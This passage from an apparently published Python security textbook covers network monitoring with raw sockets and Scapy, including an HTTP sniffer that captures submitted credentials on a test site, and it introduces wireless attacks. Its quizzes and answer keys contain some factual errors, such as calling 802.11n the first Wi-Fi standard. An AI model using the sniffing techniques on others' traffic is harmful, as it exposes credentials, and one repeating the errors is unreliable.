2.  ff:ff:ff:ff:ff:ff MAC address indicates broadcasting. True/False
3.  TTL is a technique that lists the routers that the packet goes through to reach the target machine. True/False
4.  The ICMP Type 8 indicates an unreachable destination, the source receives a message stating that a problem has occurred when delivering a packet. True/False
5.  Code 1 indicates an unreachable protocol, will only occur if the destination host was reached, but not running UDP or TCP. True/False
6.  Opcode shows the nature of the ARP message: 1 for the ARP request and 2 for the ARP reply. True/False
7.  Steganography is the art of hiding data inside images or audio files and send them over or out of the network. True/False

# [Programming Questions](#toc.xhtml_s179a)

1.  all_protocols() function in the Nmap module gives us the current network that we scanned. True/False
2.  ip.display() shows the object’s characteristics in Scapy. True/False
3.  ans.summary represents the “send” and “receive” functions, as they are the heart of Scapy. True/False
4.  RandShort is used to apply a random destination port. True/False
5.  In Scapy, hwsrc is used to identify the target IP. True/False

# [Programming Challenge](#toc.xhtml_s180a)

Tony is an attacker who wants to conduct a port scanner but the firewall will drop any packet that doesn’t have a timestamp. Use Scapy and create a packet that has a timestamp to reach its destination.

# [Further Readings](#toc.xhtml_s181a)

*   **Craft packets Scapy: [https://0xbharath.github.io/art-of-packet-crafting-with-scapy/](https://0xbharath.github.io/art-of-packet-crafting-with-scapy/)**
*   **Scapy: [https://scapy.readthedocs.io/en/latest/introduction.html](https://scapy.readthedocs.io/en/latest/introduction.html)**
*   **ICMP Codes: [http://www.networksorcery.com/enp/protocol/icmp/msg3.htm](http://www.networksorcery.com/enp/protocol/icmp/msg3.htm)**

# [Answers](#toc.xhtml_s182a)

# [General Questions](#toc.xhtml_s183a)

1.  True
2.  True
3.  True
4.  False
5.  False
6.  True
7.  True

# [Programming Questions](#toc.xhtml_s184a)

1.  True
2.  False
3.  False
4.  True
5.  False

# [CHAPTER 6](#toc.xhtml_c06)

# [Network Monitoring with Python](#toc.xhtml_c06)

In the previous chapter, we have learned how to use the ACK-SYN – UDP – ICMP – UDP-DNS methods to perform port scanning, network discovery, and creating custom packets, but we have learned these techniques and used the methods from an offensive side. In this chapter, we will learn to use these methods from the defensive point of view or blue team eye and learn how to monitor the network.

# [Structure](#toc.xhtml_s185a)

In this chapter, the following topics will be covered:

*   Understanding Network Monitoring
*   Network Monitoring & its Importance
*   Understanding Network Tools
*   Security Operation Center (SOC)
*   Network Monitoring Using the Socket Library
*   Monitoring and Analysis with SCAPY
*   Scapy HTTP Monitoring
*   Scapy DNS Monitoring
    *   Scapy Analyze PCAP

# [Objectives](#toc.xhtml_s186a)

By the end of this chapter, you will understand the basic techniques of network monitoring, why corporates and governments need network monitoring, its tools and how it works such as SNMP, SYSLOG, and WMI.

You will understand what Security Operation Center (SOC) is.

You will have a good understanding of the socket library address family and their different types.

You will learn to create a network sniffer using the socket library of different layers like TCP, IP, and Ethernet.

You will be able to create an advanced sniffer using the Scapy library and detect malicious connections.

You will gain the skill to sniff HTTP requests and read the payloads from HTTP packets.

You will understand how to create a script that sniffs the DNS requests.

In the final part of this chapter, you will create scripts that can analyze PCAP files offline and create custom functions that extract specific information from the PCAP file.

# [Understanding Network Monitoring](#toc.xhtml_s187a)

Network monitoring is a critical process for IT, as network assets like switches, firewalls, servers, VM's, and routers are being monitored for any fault and to track the performance continuously to optimize their availability and help to prevent network downtime and failures which affects the business process.

Network monitoring is one of the blue teams which are a group of incident response consultants who stop sophisticated types of cyberattacks and threats, where all the network components are under monitoring like firewalls, server’s routers, switches, and virtual machines. The reason and the purpose of monitoring are to identify the network assets. Network performances are measured by identifying the issues and problems by gathering network data and enhancing the network performance. It decreases the risks by capturing and identifying the malicious behavior and tracks the network for internal and external threats. Also, many companies are searching for maintained compliance and network monitoring. It is a critical key to meet compliance certificates like PCI DSS, ISO 27001, and HIPAA and these regulations require network monitoring which is the best security practice for networks:

![](images/Figure-6.1.jpg)

**Figure 6.1:** Main Components of a Network

**Note: Non-critical assets of a network consider an entry point to reach critical devices or servers, in other words, a client-side attack. So, security measures should be implemented on endpoints and printers.**

# [Network Monitoring and Importance](#toc.xhtml_s188a)

There are many ways and techniques to monitor a network. We will have a look at the best practices and the basic components of network monitoring that are critical to keeping track of. To apply successful monitoring on a network, you need to make sure of the availability of these keys.

Device’s availability: The devices here are referring to all the elements on the network like servers, switches, routers, and security controls. To make sure that monitoring is active, we should keep a track of all the network devices that are available, especially the critical servers. There are many techniques to check device availability, the general techniques like Ping is the friendliest admin tool to check the availability, SNMP which is a network management protocol that works in the application layer, and is used to exchange information between hosts inside the network and is supported by the monitoring software.

*   **Data and Protocols Monitor**: Every network contain various elements as we have discussed before, these elements transfer data or information between them, the data contain information about the status, performance, and health of these elements. Monitoring should be able to gather the data and present them in a human-readable format, and the protocol to gather information between the monitored software and monitored elements.
*   **Traffic monitoring**: This monitors all the incoming and outgoing data on your network, in which we track the malicious behavior or leaked data.
*   **Security monitoring**: Keeps an eye on the security controls on the network like malware, antivirus protection, firewall, IDS, and so on, are working and are up to date.
*   **Storage monitoring**: This monitors the storage capacity and disks space on the server, to prevent the disk space from getting full.

# [Understanding Network Tools](#toc.xhtml_s189a)

Network monitoring tools use many techniques to test the network devices and server’s performance, availability, and functionality. These are generally used to collect data over the network like the following:

*   **SNMP**: SNMP is divided into two mechanisms, the regular SNMP which works on port **`161`** and the second one is the SNMP trap that works on port **`162`**. SNMP Trap sends alert messages from the monitored device to the network monitoring tool or solution. The regular SNMP queries from the network monitoring solution to the monitored devices or server for health statuses. SNMP bundles the SNMP agent, the agents must be enabled and configured to be able to communicate with the **Network Management System** (**NMS**).
*   **SNMP Manager**: It is a management system that is responsible to communicate with the SNMP agent that is being implemented on network devices. SNMAP functions get the responses and queries from the agents and set variables to agents.
*   **SNMP agent**: We can say it’s a program that is packaged within the network element. This allows collecting all the management information databases from the network element locally and sends it to the SNMP manager.
*   **SNMP Strings**: SNMP depends on the community string or security strings which acts like a username and password that is used for authentication. If we want to access the router or device statistics we send the correct community string, if it’s correct the target device will respond with the requested information. The default community string is public. Note that SNMPv1, 2, and 2c use community strings, in SNMPv3 it uses usernames and passwords along with an encryption key.

The issue with the community string is sent over the network with clear text, so anyone can intercept the traffic and know the community string and gain unauthorized access to the targeted network devices which make him/her access the organization network devices. We test the SNMP community strings through the **`SNMP-check`** tool in kali Linux through the command **`SNMP-check <ip address>`**:

![](images/Figure-6.2.jpg)

**Figure 6.2:** The SNMP-check tool tests the default community string

As we saw in *[Figure 6.2](#c06.xhtml_fig6_2)*, SNMP gives us the system information, user accounts, and network information, however, it not only gives us information, it gives us other information that helps us to understand the organization network and how it works such as running process, TCP connections and listening ports and software components. To install and configure SNMP on windows, apply the following steps:

1.  Go to program and features in the control panel
2.  Go to - Turn Windows features on or off
3.  Checkmark the box on SNMP to install
4.  To configure community string go to services
5.  At SNMP service click on the security tap
6.  At accepted community name click added and put your community name
    *   **Windows Machine Interface (WMI)**: It's a protocol that is used for monitoring Microsoft Windows-based servers and applications. WMI only works for windows-based environments. WMI can monitor almost everything on Windows servers that we are used to monitoring with SNMP. One of WMI disadvantages is that it consumes more CPU and memory processes than SNMP.
    *   **Syslog**: It's an automated messaging system that sends messages when an incident or event affects a network element or device. We can configure the network device to send messages when the network device faces an error. Such as a configuration error or an unexpected shutdown. These messages are also helpful for security systems.

# [Security Operation Center SOC](#toc.xhtml_s190a)

Nowadays, most companies and government entities are moving towards the **Security Operations Center** (**SOC**) which is a centralized command center for the government or organization cybersecurity. It can monitor the organization's security postures 24/7 to identify potential threats. The main advantage of SOC is to centralize all the security operations.

The SOC team is responsible for detecting, analyzing, and responding to cybersecurity threats and incidents using a combination of cybersecurity solutions. SOC must have the complete visibility of the business threat landscape that includes all devices endpoints, servers, and software, for example, a SOC can protect a blind spot. SOC can collect logs as data is important for SOC and is the key information for data analysis.

# [Network Monitoring Using Socket Library](#toc.xhtml_s191a)

Packet sniffing is a process that captures network packets to analyze their content. Sniffing packets are used for troubleshooting network problems or detecting malicious behavior.

The following are the sniffing methods:

*   IP-based sniffing
*   ARP-based sniffing
*   MAC-based Sniffing

Python being very effective when it comes to network monitoring, forensics, and packet capturing. There are many tools for network monitoring like Wireshark or **`Tcpdump`**, but skilled programmers prefer to build their tools that offer flexibility to them. Before we build a script, we need to understand how to use the INET family raw socket, the address family is the following:

| **`AF_UNIX`** | **For domain sockets** |
| **`AF_INET`** | Used for IP version 4 |
| **`AF_INET6`** | Used for IP version 6 |
| **`AF_LOCAL`** | For local communication |
| **`AF_AX25`** | Used for Amateur Radio AX.25 |
| **`AF_PACKET`** | Used for Low-level packet interface |
| **`AF_ALG`** | Used for Interface to kernel crypto API |
| **`AF_NETLINK`** | Used for Kernel user-interface device |
| **`AF_IPX`** | Used for Novell IPX |
| **`AF_APPLETALK`** | Used for Appletalk DDP |
| **`AF_X25`** | Is Reserved for X.25 project |

The following table is a type of socket. The below values are the possible values of the socket:

| **`SOCK_DGRAM`** | **Used for Datagram (connection-less) socket** |
| **`SOCK_STREAM`** | Used for Stream (connection) socket |
| **`SOCK_SEQPACKET`** | Used for Sequential packet socket |
| **`SOCK_PACKET`** | Used for Linux-specific method to get packets at the development level |
| **`SOCK_RAW`** | Used for RAW socket |
| **`SOCK_SEQPACKET`** | Used for Sequential packet socket |

Let’s start to create a basic packet sniffer using the socket library. In the following script, we are going to use the RAW socket that provides access to the underlying protocols. Kindly note the following will run under the Linux operating system and in some OS it may require root access to be able to run the script:

![](images/Figure-6.3.jpg)

**Figure 6.3:** Basic – Packet Sniffer

As we can see in *[Figure 6.3](#c06.xhtml_fig6_3)* we have imported the socket module, in line number 4, we have created the INET raw socket, in lines 5 and 6 we created an infinite loop, the **`recvfrom`** method helps us to receive all the data from the socket, the (**`65565`**) is the maximum buffer size. When we run our script, it will give us the following result:

**`Sudo python3 name.py`**

![](images/Figure-6.4.jpg)

**Figure 6.4:** Basic – Packet Sniffer

The data we have received in *[Figure 6.4](#c06.xhtml_fig6_4)* is not readable for humans, so we need to parse the data we receive from the packets. **Note**: To contain the following, you need to understand the Ethernet header in *[Chapter 4, Python Services Identifications - Ports and Banner](#c04.xhtml)*:

![](images/Figure-6.5.jpg)

**Figure 6.5:** Ethernet Header

In the following script, we need to understand and read the Ethernet frame, so the most important parts are the sender MAC which is most probably our computer, the receiver which will be the router, the protocol type, and the data or the payload inside the packet:

![](images/Figure-6.6.jpg)

**Figure 6.6:** Script Packet Sniffer MAC

In *[Figure 6.6](#c06.xhtml_fig6_6),* we imported the socket module and **`textwrap`** which give us a pretty-printing text output and module **`struct`** which used for handling binary data which is stored in files or network connections and it uses format strings as it performs conversions between C structs and the Python values, in other words, it converts from and to bytes format.

In line 15, we created a function for Ethernet and named it **`ethernet`** which will read any 0 and 1 that passes through the network and make it readable for humans to pass (**`packet_data`**). In line 16, we needed to get the sender MAC, destination MAC, and protocol type, so we mentioned **`struct.unpack`** to unpack the data we receive, (! 6s 6s H) the first (6s) it represents the 6 bytes of the destination MAC and the second 6s represents the 6 bytes of the source MAC, the (**`H`**) represents the 2 bytes of protocol type which is an integer, and finally, we get the (**`packet_data`**) which is the first 14 bytes we are looking for.

In line 17, we return the information of the unique values which are more readable by creating the **`socket.htnos (protocol)`** method. Until now the MAC addresses will return in a format without the separated columns between MAC values which is not fully readable. So, In lines 20 and 21, we created the **`read_mac_addr`** function using the map function which applies the given function to each item of an iterable list, tuple, and so on, and return the results separated by columns after every 2 decimals (02x) and return in upper case.

In line 6, we created the main function and it will loop forever until we stop it. We added **`socket.ntohs(3)`** to make the script work in all operating systems and finally, we added the **`colorama`** module to have colored output. After we execute our script, we will get the following results:

![](images/Figure-6.7.jpg)

**Figure 6.7:** Script Packet Sniffer MAC – Results

As we saw in *[Figure 6.7](#c06.xhtml_fig6_7),* we have got the sniffed source, destination MAC and protocol type, however, we need to sniff IP and TCP, to be able to see the visited websites and network activity. So, we will sniff the IP and TCP packets using the socket module:

![](images/Figure-6.8.jpg)

**Figure 6.8:** Script Packet Sniffer IP and TCP Part 1

We have already created the Ethernet function that will display to us the sniffed MAC addresses which are represented in *[Figure 6.8](#c06.xhtml_fig6_8)* from line 56 to line 64. In line 66, we have created another function - **`packet_data`** which will allow us to sniff IPv4 packets, in line 68 we have created the variable (**`version_header_len`**) which is equal to (**`packet_data[0]`**) as the packet header version data will be the first byte.

In line 69, (**`version_header_len>>4`**) number 4 means it will leave with the version number as it is combined with the length. In line 70 the (! 8x B B 2x 4s 4s) is the format that will be used to unpack the data of the IPV4 header and **`packet_data[20]`** is the data that is 20 bytes long.

In line 71, we used the return value to return the information we gathered which is the header and the payload which is the actual data by mentioning **`packet_data[header_len:]`**. From line 75 to line 76, we created a function that takes the data and converts them into a string and joins them with a dot to be able to read the IP address in their format.

The last function we are going to discuss is the TCP packet which starts in line 79, in line 80, we know the source and the destination port, the sequence number, and acknowledgement. We need to know the offset, reserved, and TCP flags which all of them are 16 bit in total. And we used the format (! H H L L H) to unpack the TCP packet.

To know the offset alone, we need to take it from the 16-bit block so in line 81, we shift the offset to 12 bit and from line 82 to 87, we get the flags and extract the flags the same as we extract the offset and finally in line 89, we return the data that we mentioned before:

![](images/Figure-6.9.jpg)

**Figure 6.9:** Script Packet Sniffer IP and TCP Part 2

Since we have created all the functions, we need to sniff the ethernet, IP and TCP packets. We need to print this information, in *[Figure 6.9](#c06.xhtml_fig6_9)* we have used the if condition to test the protocol type so if its protocol number is 8, we will print the ethernet packet, if the protocol number is 6, we will print the TCP packet, and so on. When we execute the script, it shows the following results:

![](images/Figure-6.10.jpg)

**Figure 6.10:** Script Packet Sniffer IP and TCP Part 3

As we can see in *[Figure 6.10](#c06.xhtml_fig6_10),* we have got the results of the sniffed packets, the source, and destination MAC address of the ethernet packet and in the IP header we got the IP version, source, destination IP, .etc., and TCP header information.

# [Monitoring and Analysis with SCAPY](#toc.xhtml_s192a)

Till now we have created a script that sniffs our network and gathers the information that we need for network analysis like ethernet, TCP, and IP header. So, what about the juicy and hanging fruit information like visited domains and submitted credentials? In that case, SCAPY is the better module to use for that task. But before going to that part let us see how SCAPY can sniff our network and its capabilities. Scapy has a built-in function called **`sniff()`** which helps to capture the traffic:

![](images/Figure-6.11.jpg)

**Figure 6.11:** Scapy – Sniff function

As we saw in *[Figure 6.11](#c06.xhtml_fig6_11)* we used the **`sniff`** function and **`count(8)`** indicates the number of packets we want to **`sniff`**, **`iface`** related to our network interface name, and finally the summary to print the results. The results show us the sniffed UDP and TCP packets:

![](images/Figure-6.12.jpg)

**Figure 6.12:** Scapy – Sniff function

As we can see in *[Figure 6.12](#c06.xhtml_fig6_12)* we just pinged the google IP address and used Nmap by applying the SYN scan technique for the google domain, so if we want to sniff the traffic related to the google domain only, we will use the **`filter`** function in Scapy:

![](images/Figure-6.13.jpg)

**Figure 6.13:** Scapy – Sniff function

In *[Figure 6.13](#c06.xhtml_fig6_13)* we used the filter function and put the IP addresses we want to sniff and count number which is 4 packets and the results show us the ICMP packets that we apply using ping and the second part shows the SYN packets. So, let’s exit our Scapy Terminal and start writing scripts that can sniff packets:

![](images/Figure-6.14.jpg)

**Figure 6.14:** Scapy – Simple Packet Sniffer

As we see in *[Figure 6.14](#c06.xhtml_fig6_14)* we have imported the **`scapy`** modules, we created a function called **`callback`**, we already know that **`.summary`** will let us see a quick look in the packets but if we want to see more information inside the packets, we will use **`pkt.show`** in line 4\. In line 6, we used the sniff method and mentioned the interface we want to be seen, and filter to see only the TCP packets. We can change the filter to IP or ARP, and prn for sending the **`pkt`** to callback and finally store for not storing any packets received:

![](images/Figure-6.15.jpg)

**Figure 6.15:** Scapy – Simple Packet Sniffer - results

As we see in *[Figure 6.15](#c06.xhtml_fig6_15)* when we executed our script it gives us the ethernet, IPv4, and TCP header information. And as we can see, scapy gave us what the information socket module gave us before, but with fewer lines. Sometimes we are interested in specific information that will help us in our assessment like an incident responder that wants to detect possible malicious IP connections or a blue team that wants to analyze the network traffic. Let us create a scenario that we can identify one malicious IP we found in one of our operating system or SOC logs and we want to see if this IP has a connection with the **command-and-control center** (**C&C**). Let’s use scapy to identify that possible connection:

![](images/Figure-6.16.jpg)

**Figure 6.16:** Scapy – Malicious Connection Detection

In *[Figure 6.16](#c06.xhtml_fig6_16)* our script started with the imported **`scapy`** and **`colorama`** modules, in line 4 we identified our network interface we want to sniff, in line 6 we started a new function called **`ip_packet`**. In line 7, we used the **`packet.getlayer`** method to test the existence of the layer and return the layer.

In line 8, we mentioned the source and destination IP. In line 9, we used the **`if`** condition and see the mentioned google IP just for an example. If it is found in our sniffed packet, then it will alert as a malicious IP and note that if we remove the if condition it will sniff the traffic. In line 15, we used **`iface`** for the network interface that we already identified in line 4 and used the filter that we are interested only in the IP layer. When we execute our script, it will show us the following results:

![](images/Figure-6.17.jpg)

**Figure 6.17:** Scapy – Malicious Connection Detection - Results

As we see in *[Figure 6.17](#c06.xhtml_fig6_17)* our script started to execute and sniffed the traffic at the network interface **`eth0`** and once we open google.com from our browser, it detected it as a malicious IP connection.

# [Scapy HTTP Monitoring](#toc.xhtml_s193a)

Many malware attacks hit organizations and once it’s inside the organization's internal network, it connects to the command and control center through DNS, HTTP, or HTTPS to tell the malware what function to do, so sniffing or monitoring HTTP or HTTPS is essential to blue team or incident response team. Let us create a simple script using **`scapy`** to sniff the HTTP requests:

![](images/Figure-6.18.jpg)

**Figure 6.18:** Scapy – HTTP sniffer

As we see in *[Figure 6.18](#c06.xhtml_fig6_18)* we have imported the functions from **`scapy`**. From line 4, we have created a function called (**`packet`**), in line 5, we used the if function to make sure that it has a data payload when we called the function **`callback`**.

In line 6, we used the if function when the destination port is equal to 80\. We print the source and destination port, it prints out the source and destination IP and the destination port and packet payload which will read the raw data by using (bytes) in line 8\. In line 11, we used the sniff method and filter for the TCP layer. When we execute our script, it will give us the following results:

![](images/Figure-6.19.jpg)

**Figure 6.19:** Scapy – HTTP sniffer - Results

As we can see in *[Figure 6.19](#c06.xhtml_fig6_19)*, we have opened the **`vulnweb`** website **[http://testhtml5.vulnweb.com/#/popular](http://testhtml5.vulnweb.com/#/popular)** just for test and have got GET and POST requests and we got the submitted credentials. Note that the preceding script can sniff HTTP and for HTTPS, it scans the sniff only on the header, not the payload but we can use **`sslstrip`**.

Scapy supports SSL/TLS layers], it is compatible with **`scapy 2.4.0`**, you can install through (**`pip install scapy-ssl_tls`**) you can verify your installation by opening **`scapy`** and type the following commands:

**`>>>fromscapy_ssl_tls.ssl_tls import TLS`**

**`>>> TLS`**

**`<class 'scapy_ssl_tls.ssl_tls.SSL'>`**

# [Scapy DNS Monitoring](#toc.xhtml_s194a)

Many malicious malware is establishing **Command and Control** (**C2**) communication over DNS and in some incidents, it has been used to exhilarate data because DNS port 53 is almost open on firewalls and systems to transfer the DNS queries. The malware uses DNS to send query strings over DNS. So, monitoring DNS is essential for blue teams and incident response teams. We are going to create a simple script that sniffs the DNS communications using Scapy:

![](images/Figure-6.20.jpg)

**Figure 6.20:** Scapy – DNS sniffer

As we have seen in *[Figure 6.20](#c06.xhtml_fig6_20)* that we have imported the functions from the **`scapy`** module. In line 5, we used the **`while`** loop to keep the sniffer running, in line 6, we used to filter for the TCP protocol and SYN packets on port **`53`**, we also used the session method as **`sniff()`** provides sessions that dissects the flow of the packets seamlessly, we used **`prn=IPSession`** which defragments the IP packets to make a stream usable by prn and we print out the results:

![](images/Figure-6.21.jpg)

**Figure 6.21:** Dnsenum Tool

We used **`dnsenum`** which is the DNS enumeration tool as it locates the DNS servers and DNS entries. We used the tool to check the google domain. On the other hand, we execute our script to see the results:

![](images/Figure-6.22.jpg)

**Figure 6.22:** Scapy – DNS sniffer - Results

As we see in *[Figure 6.22](#c06.xhtml_fig6_22)* our DNS sniffer can catch the DNS queries to google.com.

# [Scapy Analyze PCAP](#toc.xhtml_s195a)

In many situations, the blue team has a PCAP file that needs to be analyzed either for network troubleshooting or to detect malicious connections. Scapy is good at handling the PCAP file. Although, Scapy consumes a lot of memory when it comes to analyzing larger packets. Scapy also reads each packet as a class which takes a toll on memory, so it's a good choice if we want to read large PCAPs:

![](images/Figure-6.23.jpg)

**Figure 6.23:** Scapy – Read PCAP

In *[Figure 6.23](#c06.xhtml_fig6_23)* we saw that **`rdpcap`** is a **`scapy`** method to read a PCAP file and it tell us how many TCP, UDP, and ICMP packets are in the PCAP file:

![](images/Figure-6.24.jpg)

**Figure 6.24:** Scapy – Read PCAP

In *[Figure 6.24](#c06.xhtml_fig6_24)* we set the (**`a`**) variable equal to **`rdpcap`** to read the PCAP file and **`len(a)`** indicates the number of packets inside the PCAP file, if we want to analyze a single packet, we can choose the packet a number **`pkt = a[3]`**. We can print the packet information by typing **`str(pkt)`**, we can also print the packet in hex by typing **`hexdump(pkt)`**:

![](images/Figure-6.25.jpg)

**Figure 6.25:** Scapy – Read PCAP

In *[Figure 6.25](#c06.xhtml_fig6_25)* we can print the information of a specific packet by typing **`pkt.show()`** and as we can see it give us the destination and source MAC address, destination, source IP and the type of FLAG. We can create a script that can read specific information like source and destination IPs only:

![](images/Figure-6.26.jpg)

**Figure 6.26:** Scapy – Read PCAP – Custom Information

In *[Figure 6.26](#c06.xhtml_fig6_26)* we created a function **`IPsAction`** which allows us to create a custom function that extracts only the source and destination IPs from the PCAP file, we used **`prn`** which allows us to pass the function that will execute with every single packet we sniffed and then return the information we needed:

![](images/Figure-6.27.jpg)

**Figure 6.27:** Scapy – Read PCAP – Custom Information

In *[Figure 6.27](#c06.xhtml_fig6_27)* when we executed our script, we extracted only the source and destination IP from the PCAP file and ignored any other information. Let’s create a script that will catch only DNS requests inside the PCAP file for detecting any connection to malicious domains:

![](images/Figure-6.28.jpg)

**Figure 6.28:** Scapy – Read PCAP – DNS

In *[Figure 6.28](#c06.xhtml_fig6_28)* we created a new variable for the **`rdpcap`** method to read from the PCAP file, in lines 5 and 6, we used the **`for`** loop and if function to go through every packet if DNSRR was found, it will print the domain name:

![](images/Figure-6.29.jpg)

**Figure 6.29:** Scapy – Read PCAP – DNS Results

As we see in *[Figure 6.29](#c06.xhtml_fig6_29)* the script goes through every single packet and prints only the domain name of the DNS requests.

# [Conclusion](#toc.xhtml_s196a)

In this chapter, we started by reading about network monitoring, why different entities need it, what are the techniques and tools of network monitoring, and how SNMP works inside the network. We also learned about the Security Operation Center (SOC), the socket library addresses family and their use.

In the practical part, we learned how to create a script that can sniff the different network-layer and how to read different layers’ headers to use them in our sniffer script. We gained the skill of how to monitor a network with the Scapy library and how to use Scapy to detect the malicious connections. We also understood how to create a Scapy script that can monitor the HTTP and DNS protocols and extract the packet payload from them.

At the end of the chapter, we learned how to use Scapy to read the offline PCAP files and how to create custom functions to extract certain information from the packets.

In the next chapter, we will have a deeper understanding of the 802.11 packet header and how are different tools being used nowadays in attacking wireless networks. We will gain the skill to create scripts to capture SSID using Python and get access to the access points clients. We will understand how the death authentication attack occurs, how to flood MAC addresses and finally, how to find and identify the hidden wireless networks.

# [Multiple Choice Questions](#toc.xhtml_s197a)

# [General Questions](#toc.xhtml_s198a)

1.  Non-critical network assets do not consider an entry point to reach critical devices. True/False
2.  **Security Monitoring:** This monitors all the incoming and outgoing data on the network, in which we track the malicious behavior or leaked data. True/False
3.  SNMP agent is a program that is packaged within the network element. This allows collecting all the management information databases. True/False
4.  Socket AF_PACKET is used for local communication. True/False
5.  SOCK_STREAM is used for the sequential packet socket. True/False
6.  SNMP Strings is a community string or security string which is acts like a username and password that is used for authentication. True/False

# [Programming Questions](#toc.xhtml_s199a)

1.  Struct module is used for handling the binary data which is stored in files or network connections. True/False
2.  (! 6s 6s H) is used for the ethernet format. True/False
3.  (! 8x B B 2x 4s 4s) is used for the TCP format. True/False
4.  packet.getlayer method tests the existence of the layer and returns the layer. True/False
5.  sniff() method provides sessions that dissects the flow of the packets seamlessly. True/False
6.  str(pkt) prints the packet information. True/False

# [Programming Challenge](#toc.xhtml_s200a)

An attacker has sent a malicious payload inside a ICMP packet. The blue team captures the network packets. Create a script that can extract the ICMP packet from the offline PCAP file and extract the malicious payload.

# [Further Readings](#toc.xhtml_s201a)

*   **Scapy documentation: [https://docs.scrapy.org/en/latest/](https://docs.scrapy.org/en/latest/)**
*   **Socket Inet address family: [https://docs.python.org/3/library/socket.html](https://docs.python.org/3/library/socket.html)**

# [Answers](#toc.xhtml_s202a)

# [General Questions](#toc.xhtml_s203a)

1.  False
2.  True
3.  True
4.  False
5.  False
6.  True

# [Programming Questions](#toc.xhtml_s204a)

1.  True
2.  True
3.  False
4.  True
5.  True
6.  True

# [CHAPTER 7](#toc.xhtml_c07)

# [Attacking Wireless with Python](#toc.xhtml_c07)

In the previous two chapters, we have learned how to gain the knowledge and skills to conduct penetration testing using Python to networks and how to perform port scanning and identify network services. We also learned how to sniff and manipulate the network packets and how to monitor and identify malicious connections.

In this chapter, we will go deeper into the wireless networks and their different encryption methods, we will also learn how to exploit the wireless networks since WiFi has become one of the main targets for criminals to access organizations assists and highly required assessment by the organizations and governments.

# [Structure](#toc.xhtml_s205a)

In this chapter, the following topics will be covered:

*   Deeper into the 802.11 Packet Headers
*   Wireless Frequency and Channels
*   Wireless BSSID and SSID and ESSID
*   Wireless Encryption Family
*   Wired Equivalent Privacy (WEP)
*   Cracking WEP Key
*   WiFi Protected Access (WPA)
*   WiFi Protected Access ll (WPA2)
*   Cracking WAP/WPA2 Key
    *   WPA/WPA2 Phishing Attack (Evil Twin)
    *   WiFi Protected Access lll (WPA3)
    *   Wireless (SSID) Using Python
    *   Death Authentication Using Python

# [Objectives](#toc.xhtml_s206a)

By the end of this chapter, you will be able to:

*   Understand the 802.11 packet headers, how are the wireless connections happening in the background, understand the wireless frequency, and the channels moving to wireless BSSID and SSID and ESSID and the purpose of each of them.
*   Understand different types of wireless encryptions (WEP - WPA - WPA2 - WPA3) and the weakness of each of them from an offensive perspective.
*   Know how to crack the WEP encryption key and how to use the dictionary method to attack the WPA/WPA2 keys.
*   Know how to use the evil twin method to attack WPA/WPA2 and understand how KRACK occurs.
*   Create a Python script that can scan close networks and grab the information like SSID, BSSID, channel, and encryption.
*   Create a script that can send death packets which allows to disconnect clients from the access point and grant the 4-way handshake.

# [Deeper into the 802.11 Packet Headers](#toc.xhtml_s207a)

The understanding of how cracking or attacking wireless networks requires understanding the working of wireless networks in the first place.

Wireless networks use radio waves, like radios, the communications across the wireless networks are like two-way radio communications. First, a PC or laptop wireless adapter translates the data into radio signals and receives it using the antenna. Second, the wireless router receives the signal and then decodes it. The information is sent to the internet using a physically wired ethernet connection and the same process works in reverse.

# [Wireless Frequency and Channels](#toc.xhtml_s208a)

Wireless uses frequencies of 2.4 GHz or 5 GHz. This frequency is higher than the one used for mobiles or televisions. The higher frequency allows holding more data. 802.11 networking standards come in several flavors:

*   **802.11n**: It was the first version. It was the slowest one and not commonly used during those days.
*   **802.11b**: This version works in the 2.4 GHz frequency, it handles data up to 11 megabits per second, and uses CCK coding (complementary code keying).
*   **802.11g**: This version also works in 2.4GHz frequency but we can say faster than 802.11b as it can handle data up to 54 megabits per second, and it's faster as it uses more efficient coding techniques (OFDM).
*   **802.11a**: This version works in 5GHz and can hold data up to 54 megabits per second. Also, it uses OFDM coding. It contains new standards like 802.11n and is faster than 802.11g.

From the OSI layer perspective, only 2 layers are different from the ethernet link layer which uses 802.11n instead of ethernet and the physical layer which uses the radios instead of wires. The other layers are the same which has the IP address, TCP, and UDP.

WiFi networks operate on 2.4GHz (892.11b/g/n) or 5GHz (802.11a/n) frequency as we mentioned before. This frequency is divided into smaller bands known as channels, we can say channel (1) is the lowest **`frequency.t.`** Three of 11 channels can operate at the same time without overlapping or interfering, they are channels 1, 6, and 11 and every channel of them is 20MHz. If your next-door neighbor is using channel 2 and you are using channel 1, it should use channel 11 or 6 to avoid overlapping. In 5GHz 802.11n, it offers up to 23 non-overlapping channels.

# [Wireless BSSID and SSID and ESSID](#toc.xhtml_s209a)

BSSID, SSID, and ESSID all have different meanings and describe different sections in a wireless network. **Service Set Identifier** (**SSID**) is simply the name of the network you are connected to as every wireless network needs a unique name and SSID that plays a big role in wireless phishing attacks which we will discuss later in this chapter. Almost all the devices nowadays can identify the available SSID networks within the range.

**Basic Service Set Identifiers** (**BBSID**): BSSID is the MAC address of the **access point** (**AP**) or the radio interface that the users are currently connected to. Each access point has a range of MAC addresses assigned to them.

**Note: Identifying the BSSID is important to conduct wireless cracking attacks which we will learn later in this chapter.**

**Extended Service Set Identifier** (**EESID**): ESSID is smaller than SSID, but ESSID is used across multiple access points. We can identify the information of the current wireless network we are connected to by typing this command in Linux (**`sudo iwlist`** scanning):

![](images/Figure-7.1.jpg)

**Figure 7.1:** Wireless network information

As we can see in *[Figure 7.1](#c07.xhtml_fig7_1)* the MAC address of the access point is there which is the BSSID and the channel which is (6) and finally, the ESSID which is our wireless network name.

So, let’s gather the information we have learned above in the following figure:

![](images/Figure-7.2.jpg)

**Figure 7.2:** 802.11 Association Process

Access point announces their availability to all clients by sending something called **Beacon frame**, which holds the BSSID, SSID, and so on. Establishing a complete communication process between a client and access point requires the communication state to be authenticated and associated otherwise if the communication state is not authenticated or not associated the communication process will fail. To understand furthermore, let us see the following steps:

1.  The client will **`send probe`** requests to discover all the nearby 802.11 networks.
2.  The access point will receive the probe request, if the client has at least one common supported data rate, it will send back the **`probe response`** which is its SSID, encryption type, and so on.
3.  The client will choose the selected network and send an authentication request which will contain its identity and open the sequence to 0x0001.
4.  The access point will respond to its authentication and open the sequence to 0x0002.
5.  If the client failed to authenticate, the access point will respond with a death-authentication packet to change the state to the unauthenticated and unassociated state.
6.  If the client succeeds in authentication the access point will send an authentication response. The client will send an association request to the access point which is the supported data and SSID of AP.
7.  The access point will send an association response that contains the association ID and then success data transfer will begin.

# [Wireless Encryption Family](#toc.xhtml_s210a)

